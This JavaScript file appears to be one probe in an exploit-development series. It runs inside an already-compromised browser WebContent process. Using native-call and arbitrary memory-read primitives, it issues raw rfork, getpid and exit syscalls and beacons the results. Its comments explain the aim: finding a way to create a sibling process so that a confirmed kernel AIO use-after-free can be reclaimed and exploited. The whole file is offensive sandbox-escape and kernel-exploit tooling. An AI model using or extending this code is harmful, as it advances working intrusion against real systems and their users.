// probe529 — is rfork/vfork reachable from WebContent?
//
// The AIO exit-unlink UAF (probe528 confirmed: the first submission in a fresh
// mode is never unlinked, qe+4 == 0 while on the A queue) becomes a controllable
// primitive only with a sibling same-appid process to reclaim the freed 0x58 qe
// after the victim exits. fork(2) is sandbox-filtered (-1, errno untouched).
// The untested alternatives are rfork(251) and vfork(66).
//
// This probe is process-creation only: no AIO, no reclaim, no panic shape.
// R0: rfork(RFPROC|RFFDG|RFMEM|RFNOWAIT = 0x8054), getpid, errno.
//   parent: rforkret = child pid; child: rforkret = 0.
// The child exits immediately in R1; the parent continues and beacons.
const P529_FLAGS = 0x8054; // RFPROC 0x10 | RFFDG 0x4 | RFNOWAIT 0x40 | RFMEM 0x8000
let p529_fork = -2, p529_pid = -1, p529_e = -9, p529_child = false;
function poc_prepare() {
  globalThis.POC_ROUNDS = 3;
}
function poc_run() {
  const t = native_context.targets;
  const R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [
    { rax: 251, address: t.syscall_wrapper, args: [P529_FLAGS], tag: 'rfork' },
    { rax: 20, address: t.syscall_wrapper, args: [], tag: 'getpid' },
    ER,
  ];
  if (p529_child) {
    // Child: leave without touching the parent's fds or running more calls.
    return [{ rax: 1, address: t.syscall_wrapper, args: [0], tag: 'exit' }];
  }
  if (R === 1) return [
    { rax: 20, address: t.syscall_wrapper, args: [], tag: 'getpid1' },
    ER,
  ];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const geterr = () => {
    try {
      const p = v[v.length - 1];
      const x = BigInt.asUintN(64, p);
      if (x < 0x800000000n || x >= 0x900000000n) return -1;
      return read_uint32(read_memory(Number(x), 4, 'e'), 0);
    } catch (e) { return -1; }
  };
  if (R === 0) {
    p529_fork = num(v[1]); p529_pid = num(v[2]); p529_e = geterr();
    p529_child = (p529_fork === 0);
    beacon(p529_child ? 'P529C' : 'P529P', `rfork=${p529_fork}|pid=${p529_pid}|e${p529_e}`);
    return false;
  }
  if (R === 1) {
    if (p529_child) return false;
    beacon('P529', `rfork=${p529_fork}|pid=${p529_pid}|pid1=${num(v[1])}|e${p529_e}`);
    return false;
  }
  return false;
}
function poc_finish() {}
